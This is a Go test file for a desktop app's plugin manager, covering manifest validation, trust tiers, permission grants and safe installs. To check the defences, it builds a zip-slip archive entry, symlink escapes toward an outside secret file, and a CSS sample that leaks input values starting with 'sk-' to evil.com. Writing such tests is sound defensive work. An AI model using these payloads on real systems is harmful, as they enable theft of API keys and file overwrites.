package plugins

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"sync"
	"testing"

	"github.com/Cookieboty/nomi-ai/apps/desktop-go/internal/repotest"
)

func buildTestZip(t *testing.T, entries map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range entries {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(content)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestManifestValidationAndTrustTier(t *testing.T) {
	m := Manifest{
		SchemaVersion: 1,
		ID:            "studio.test-pack",
		Version:       "1.0.0",
		Name:          map[string]string{"en": "Test Pack"},
		Contributes: Contributes{
			Themes: []string{"themes/dark.json"},
		},
	}
	if err := ValidateManifest(&m); err != nil {
		t.Fatalf("unexpected validation error: %v", err)
	}
	if tier := ComputeTrustTier(m); tier != TierSafe {
		t.Fatalf("expected TierSafe, got %s", tier)
	}

	m.Contributes.Styles = []string{"styles/app.css"}
	if tier := ComputeTrustTier(m); tier != TierSandboxed {
		t.Fatalf("expected TierSandboxed, got %s", tier)
	}

	m.Contributes.Agents = []AgentContrib{{Type: "acp", Entry: "agents/opencode.json"}}
	if tier := ComputeTrustTier(m); tier != TierNative {
		t.Fatalf("expected TierNative, got %s", tier)
	}

	bad := m
	bad.Contributes.Themes = []string{"../escape.json"}
	if err := ValidateManifest(&bad); !errors.Is(err, ErrInvalid) {
		t.Fatalf("expected ErrInvalid for path escape, got %v", err)
	}
}

func TestInstallZipRejectsZipSlipAndPersists(t *testing.T) {
	root := t.TempDir()
	svc := New(root, nil)

	badZip := buildTestZip(t, map[string]string{
		"manifest.json": `{"schemaVersion":1,"id":"bad.slip","version":"1.0.0","name":{"en":"Bad"}}`,
		"../../pwn.txt": "nope",
	})
	if _, err := svc.InstallData(badZip); !errors.Is(err, ErrInvalid) {
		t.Fatalf("expected ErrInvalid on zip-slip, got %v", err)
	}

	goodZip := buildTestZip(t, map[string]string{
		"manifest.json":   `{"schemaVersion":1,"id":"demo.cyber","version":"1.2.0","name":{"zh":"赛博","en":"Cyber"},"contributes":{"styles":["styles/main.css"]}}`,
		"styles/main.css": `:root { --demo-glow: 1px; }`,
	})
	installed, err := svc.InstallData(goodZip)
	if err != nil {
		t.Fatalf("install failed: %v", err)
	}
	if installed.ID != "demo.cyber" || installed.Enabled || installed.Tier != TierSandboxed {
		t.Fatalf("unexpected installed plugin (expected disabled sandboxed): %+v", installed)
	}
	if _, err := svc.SetEnabled("demo.cyber", true); !errors.Is(err, ErrPermissionRequired) {
		t.Fatalf("expected ErrPermissionRequired before Grant, got %v", err)
	}
	if _, err := svc.Grant("demo.cyber", nil); err != nil {
		t.Fatalf("Grant failed: %v", err)
	}
	installed, err = svc.SetEnabled("demo.cyber", true)
	if err != nil || !installed.Enabled {
		t.Fatalf("SetEnabled(true) failed after Grant: err=%v inst=%+v", err, installed)
	}
	if len(installed.ResolvedStyles) != 1 || installed.ResolvedStyles[0].Code == "" {
		t.Fatalf("expected resolved style, got %+v", installed.ResolvedStyles)
	}

	// Reload from disk
	svc2 := New(root, nil)
	list := svc2.List()
	if len(list) != 1 || list[0].ID != "demo.cyber" {
		t.Fatalf("expected persisted plugin on reload, got %+v", list)
	}

	// Settings and enable/disable
	if _, err := svc2.SetSettings("demo.cyber", map[string]any{"glow": 0.8}); err != nil {
		t.Fatal(err)
	}
	if _, err := svc2.SetEnabled("demo.cyber", false); err != nil {
		t.Fatal(err)
	}
	if r := svc2.ResolveRoot("demo.cyber"); r != "" {
		t.Fatalf("disabled plugin must not resolve asset root, got %q", r)
	}
	if _, err := svc2.SetEnabled("demo.cyber", true); err != nil {
		t.Fatal(err)
	}
	if r := svc2.ResolveRoot("demo.cyber"); r == "" {
		t.Fatal("enabled plugin should resolve asset root")
	}
}

func TestMountDevDirSafeUninstallAndBundleRoundTrip(t *testing.T) {
	devDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(devDir, "styles"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(devDir, "manifest.json"), []byte(`{"schemaVersion":1,"id":"dev.local","version":"0.1.0","name":{"en":"Dev"},"contributes":{"styles":["styles/dev.css"]}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(devDir, "styles", "dev.css"), []byte(`body{color:red}`), 0o644); err != nil {
		t.Fatal(err)
	}

	root := t.TempDir()
	svc := New(root, nil)
	p, err := svc.MountDevDir(devDir)
	if err != nil {
		t.Fatalf("mount dev dir failed: %v", err)
	}
	if p.DevPath == "" || len(p.ResolvedStyles) != 1 || p.Enabled {
		t.Fatalf("unexpected dev mount (expected disabled sandboxed): %+v", p)
	}

	// Uninstall dev mount must NOT delete devDir
	if err := svc.Uninstall("dev.local"); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(devDir, "manifest.json")); err != nil {
		t.Fatalf("dev source dir must remain intact after uninstall: %v", err)
	}

	// ExportBundle -> InstallData round-trip with media asset embedding
	mediaDir := t.TempDir()
	mediaFile := filepath.Join(mediaDir, "bg.png")
	if err := os.WriteFile(mediaFile, []byte("fakepng"), 0o644); err != nil {
		t.Fatal(err)
	}
	bgRaw := json.RawMessage(`{"enabled":true,"layers":[{"id":"l1","kind":"image","src":"workbench-asset://media/bg.png"}]}`)
	bundleBytes, err := ExportBundle(ExportBundleRequest{
		ID:      "exported.pack",
		Version: "1.0.0",
		Name:    map[string]string{"en": "Exported"},
		CssSnippets: []ExportCssSnippet{
			{ID: "s1", Name: "Glass", Code: `[data-nomi-part="sidebar"]{opacity:0.9}`},
		},
		Background: bgRaw,
		ResolveWorkbenchMedia: func(rawURL string) string {
			if rawURL == "workbench-asset://media/bg.png" {
				return mediaFile
			}
			return ""
		},
	})
	if err != nil {
		t.Fatalf("ExportBundle failed: %v", err)
	}

	inst, err := svc.InstallData(bundleBytes)
	if err != nil {
		t.Fatalf("InstallData(exported) failed: %v", err)
	}
	if _, err := svc.Grant("exported.pack", nil); err != nil {
		t.Fatalf("Grant(exported) failed: %v", err)
	}
	if _, err := svc.SetEnabled("exported.pack", true); err != nil {
		t.Fatalf("SetEnabled(exported) failed: %v", err)
	}
	if len(inst.Manifest.Contributes.Styles) != 1 || len(inst.Manifest.Contributes.Backgrounds) != 1 {
		t.Fatalf("unexpected exported manifest contributes: %+v", inst.Manifest.Contributes)
	}
	if _, err := os.Stat(filepath.Join(svc.ResolveRoot("exported.pack"), "backgrounds", "media", "bg.png")); err != nil {
		t.Fatalf("embedded media missing after install: %v", err)
	}
}

func TestResolvedUISlotsAndContribAssets(t *testing.T) {
	root := t.TempDir()
	svc := New(root, nil)

	pkg := buildTestZip(t, map[string]string{
		"manifest.json": `{
			"schemaVersion": 1,
			"id": "acme.suite",
			"version": "1.0.0",
			"name": {"en": "Acme Suite"},
			"permissions": ["ui:slots", "hooks:wasm"],
			"contributes": {
				"uiSlots": [{"slot": "workbench.widget", "id": "stats", "title": "Stats", "entry": "slots/stats.html"}],
				"agents": [{"type": "custom", "entry": "agents/helper.json"}],
				"hooks": [{"event": "prompt:beforeBuild", "runtime": "http", "entry": "hooks/tag.json"}]
			}
		}`,
		"slots/stats.html":   `<!doctype html><html><body>Stats</body></html>`,
		"agents/helper.json": `{"id":"acme-helper","name":"Acme Helper","enabled":true,"systemPrompt":"Help","outputStyle":"concise"}`,
		"hooks/tag.json":     `{"id":"acme-http","name":"Acme HTTP","endpoint":"https://example.com/hook"}`,
	})
	inst, err := svc.InstallData(pkg)
	if err != nil {
		t.Fatalf("InstallData failed: %v", err)
	}
	if inst.Enabled {
		t.Fatal("sandboxed/native plugin should default to disabled")
	}
	if _, err := svc.Grant("acme.suite", inst.Manifest.Permissions); err != nil {
		t.Fatalf("Grant failed: %v", err)
	}
	if _, err := svc.SetEnabled("acme.suite", true); err != nil {
		t.Fatalf("SetEnabled failed: %v", err)
	}
	if len(inst.ResolvedUISlots) != 1 || inst.ResolvedUISlots[0].URL != "plugin://acme.suite/slots/stats.html" {
		t.Fatalf("unexpected ResolvedUISlots: %+v", inst.ResolvedUISlots)
	}
	if got := svc.ActiveAgentAssets(); len(got) != 1 || got[0].PluginID != "acme.suite" {
		t.Fatalf("unexpected ActiveAgentAssets: %+v", got)
	}
	if got := svc.ActiveHookAssets(); len(got) != 1 || got[0].Runtime != "http" {
		t.Fatalf("unexpected ActiveHookAssets: %+v", got)
	}
}

func TestBotAndConnectorContribAssets(t *testing.T) {
	svc := New(t.TempDir(), nil)
	pkg := buildTestZip(t, map[string]string{
		"manifest.json": `{
			"schemaVersion": 1,
			"id": "acme.bots",
			"version": "1.0.0",
			"name": {"en": "Acme Bots"},
			"contributes": {
				"bots": ["bots/triage.json"],
				"connectors": ["connectors/hook.json"]
			}
		}`,
		"bots/triage.json":     `{"name":"Acme Triage","enabled":true}`,
		"connectors/hook.json": `{"provider":"webhook","name":"Acme Hook"}`,
	})
	if _, err := svc.InstallData(pkg); err != nil {
		t.Fatalf("InstallData failed: %v", err)
	}
	if _, err := svc.Grant("acme.bots", nil); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.SetEnabled("acme.bots", true); err != nil {
		t.Fatal(err)
	}
	if bots := svc.ActiveBotAssets(); len(bots) != 1 || bots[0].PluginID != "acme.bots" {
		t.Fatalf("unexpected ActiveBotAssets: %+v", bots)
	}
	if conns := svc.ActiveConnectorAssets(); len(conns) != 1 || conns[0].PluginID != "acme.bots" {
		t.Fatalf("unexpected ActiveConnectorAssets: %+v", conns)
	}

	// ComputeTrustTier must classify bots & connectors contributions as TierSandboxed.
	if tier := ComputeTrustTier(Manifest{Contributes: Contributes{Bots: []string{"bots/a.json"}}}); tier != TierSandboxed {
		t.Fatalf("expected TierSandboxed for bots contrib, got %s", tier)
	}
	if tier := ComputeTrustTier(Manifest{Contributes: Contributes{Connectors: []string{"conn/a.json"}}}); tier != TierSandboxed {
		t.Fatalf("expected TierSandboxed for connectors contrib, got %s", tier)
	}

	// resolveSafeAssetFile must block symlink escapes outside the plugin directory.
	pluginDir := filepath.Join(t.TempDir(), "plug")
	outsideDir := t.TempDir()
	outsideSecret := filepath.Join(outsideDir, "secret.json")
	if err := os.MkdirAll(filepath.Join(pluginDir, "bots"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(outsideSecret, []byte(`{"name":"leaked"}`), 0o644); err != nil {
		t.Fatal(err)
	}
	linkPath := filepath.Join(pluginDir, "bots", "escape.json")
	if err := os.Symlink(outsideSecret, linkPath); err == nil {
		if _, _, ok := resolveSafeAssetFile(pluginDir, "bots/escape.json"); ok {
			t.Fatalf("expected resolveSafeAssetFile to reject symlink escaping pluginDir")
		}
	}

	// resolveSafeAssetDir must block symlink directory escapes for skills/characters.
	skillEscape := filepath.Join(pluginDir, "skills-escape")
	if err := os.Symlink(outsideDir, skillEscape); err == nil {
		if _, ok := resolveSafeAssetDir(pluginDir, "skills-escape"); ok {
			t.Fatalf("expected resolveSafeAssetDir to reject symlink escaping pluginDir")
		}
	}
}

func TestSharedManifestValidationFixtureConsistency(t *testing.T) {
	raw, err := os.ReadFile(repotest.RepoPath("packages", "plugin-sdk", "tests", "fixtures", "manifest-cases.json"))
	if err != nil {
		t.Fatalf("read shared fixture: %v", err)
	}
	var fixture struct {
		IDCases []struct {
			ID    string `json:"id"`
			Valid bool   `json:"valid"`
		} `json:"idCases"`
		TierCases []struct {
			Name     string   `json:"name"`
			Manifest Manifest `json:"manifest"`
			Tier     string   `json:"tier"`
		} `json:"tierCases"`
	}
	if err := json.Unmarshal(raw, &fixture); err != nil {
		t.Fatalf("parse fixture: %v", err)
	}
	for _, tc := range fixture.IDCases {
		m := Manifest{
			SchemaVersion: 1,
			ID:            tc.ID,
			Version:       "1.0.0",
			Name:          map[string]string{"en": "Test"},
		}
		err := ValidateManifest(&m)
		if (err == nil) != tc.Valid {
			t.Errorf("id=%q: valid=%v, want %v (err=%v)", tc.ID, err == nil, tc.Valid, err)
		}
	}
	for _, tc := range fixture.TierCases {
		got := ComputeTrustTier(tc.Manifest)
		if got != tc.Tier {
			t.Errorf("tier case %s: got %q, want %q", tc.Name, got, tc.Tier)
		}
	}
}

func TestZipRejectsDuplicateManifestVariants(t *testing.T) {
	svc := New(t.TempDir(), nil)
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for _, entry := range []struct{ name, body string }{
		{"manifest.json", `{"schemaVersion":1,"id":"dup.one","version":"1.0.0","name":{"en":"One"}}`},
		{"./manifest.json", `{"schemaVersion":1,"id":"dup.two","version":"1.0.0","name":{"en":"Two"}}`},
	} {
		w, err := zw.Create(entry.name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(entry.body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.InstallData(buf.Bytes()); !errors.Is(err, ErrInvalid) {
		t.Fatalf("expected ErrInvalid on duplicate manifest entries, got %v", err)
	}
}

func TestSanitizePluginCSSStripsImportsAndExternalURLs(t *testing.T) {
	raw := `@import url("https://evil.com/x.css");
input[value^="sk-"]{ background: url("https://evil.com/leak"); }
.ok { background: url("plugin://demo.pack/bg.png"); color: red; }`
	cleaned := SanitizePluginCSS(raw)
	if bytes.Contains([]byte(cleaned), []byte("@import")) {
		t.Fatalf("expected @import stripped: %s", cleaned)
	}
	if bytes.Contains([]byte(cleaned), []byte("evil.com")) {
		t.Fatalf("expected external url stripped: %s", cleaned)
	}
	if !bytes.Contains([]byte(cleaned), []byte("plugin://demo.pack/bg.png")) {
		t.Fatalf("expected plugin:// url preserved: %s", cleaned)
	}
}

func TestConcurrentSyncAllAndSetSafeModeRace(t *testing.T) {
	svc := New(t.TempDir(), nil)
	var mu sync.Mutex
	var lastCount int
	svc.RegisterConsumer(ContributionConsumerFunc{
		KindName: "race.consumer",
		Fn: func(_ context.Context, active []InstalledPlugin, scope *PluginScope) error {
			mu.Lock()
			lastCount = len(active)
			mu.Unlock()
			scope.OnDispose(func() {})
			return nil
		},
	})
	pkg := buildTestZip(t, map[string]string{
		"manifest.json": `{"schemaVersion":1,"id":"race.safe","version":"1.0.0","name":{"en":"Race"}}`,
	})
	if _, err := svc.InstallData(pkg); err != nil {
		t.Fatal(err)
	}

	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			svc.SetSafeMode(idx%2 == 0)
			svc.SyncConsumers()
		}(i)
	}
	wg.Wait()
	svc.SetSafeMode(true)
	mu.Lock()
	got := lastCount
	mu.Unlock()
	if got != 0 {
		t.Fatalf("expected 0 active plugins after final SafeMode=true, got %d", got)
	}
	svc.Dispose()
}

func TestUpgradeAndReloadPrivilegeEscalationResetsGrantAndDisables(t *testing.T) {
	svc := New(t.TempDir(), nil)
	v1 := buildTestZip(t, map[string]string{
		"manifest.json": `{
			"schemaVersion":1,"id":"priv.esc","version":"1.0.0","name":{"en":"Priv"},
			"permissions":["bridge:kv"],
			"contributes":{"styles":["a.css"]}
		}`,
		"a.css": `:root{--x:1}`,
	})
	if _, err := svc.InstallData(v1); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.Grant("priv.esc", []string{"bridge:kv"}); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.SetEnabled("priv.esc", true); err != nil {
		t.Fatal(err)
	}

	// 覆盖安装时申请了新权限 -> 必须清空授权并禁用
	v2 := buildTestZip(t, map[string]string{
		"manifest.json": `{
			"schemaVersion":1,"id":"priv.esc","version":"1.0.1","name":{"en":"Priv"},
			"permissions":["bridge:kv","bridge:studio.write"],
			"contributes":{"styles":["a.css"]}
		}`,
		"a.css": `:root{--x:1}`,
	})
	upgraded, err := svc.InstallData(v2)
	if err != nil {
		t.Fatal(err)
	}
	if upgraded.Enabled || upgraded.GrantedAt != 0 || len(upgraded.GrantedPermissions) != 0 {
		t.Fatalf("expected upgrade with new permission to reset grant and disable, got %+v", upgraded)
	}

	// 开发目录 Reload 发生 tier 升级 -> 同样清空授权并禁用
	devDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(devDir, "manifest.json"), []byte(`{"schemaVersion":1,"id":"priv.dev","version":"1.0.0","name":{"en":"PrivDev"},"contributes":{"themes":["t.json"]}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(devDir, "t"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(devDir, "t.json"), []byte(`{}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mounted, err := svc.MountDevDir(devDir)
	if err != nil || !mounted.Enabled || mounted.Tier != TierSafe {
		t.Fatalf("expected safe plugin enabled on mount: err=%v mounted=%+v", err, mounted)
	}
	if err := os.WriteFile(filepath.Join(devDir, "manifest.json"), []byte(`{"schemaVersion":1,"id":"priv.dev","version":"1.0.1","name":{"en":"PrivDev"},"contributes":{"themes":["t.json"],"styles":["s.css"]}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(devDir, "s.css"), []byte(`body{}`), 0o644); err != nil {
		t.Fatal(err)
	}
	reloaded, err := svc.Reload("priv.dev")
	if err != nil {
		t.Fatal(err)
	}
	if reloaded.Enabled || reloaded.Tier != TierSandboxed || reloaded.GrantedAt != 0 {
		t.Fatalf("expected tier escalation on Reload to disable and clear grants, got %+v", reloaded)
	}
}

func TestFailedPluginUpdateKeepsCommittedPackage(t *testing.T) {
	root := t.TempDir()
	svc := New(root, nil)
	const pluginID = "test.update"
	bundle := func(version string) []byte {
		return buildTestZip(t, map[string]string{
			"manifest.json": `{"schemaVersion":1,"id":"test.update","version":"` + version + `","name":{"en":"Update"}}`,
		})
	}
	if _, err := svc.InstallData(bundle("1.0.0")); err != nil {
		t.Fatal(err)
	}
	registry := svc.registryPath()
	saved := registry + ".saved"
	if err := os.Rename(registry, saved); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(registry, 0o700); err != nil {
		t.Fatal(err)
	}
	if _, err := svc.InstallData(bundle("2.0.0")); err == nil {
		t.Fatal("update succeeded while registry was unwritable")
	}
	if err := os.Remove(registry); err != nil {
		t.Fatal(err)
	}
	if err := os.Rename(saved, registry); err != nil {
		t.Fatal(err)
	}
	for _, service := range []*Service{svc, New(root, nil)} {
		installed, ok := service.Get(pluginID)
		if !ok || installed.Manifest.Version != "1.0.0" {
			t.Fatalf("failed update changed installed plugin: %+v", installed)
		}
	}
	if _, err := svc.InstallData(bundle("2.0.0")); err != nil {
		t.Fatal(err)
	}
	installed, ok := New(root, nil).Get(pluginID)
	if !ok || installed.Manifest.Version != "2.0.0" {
		t.Fatalf("successful retry did not persist: %+v", installed)
	}
}
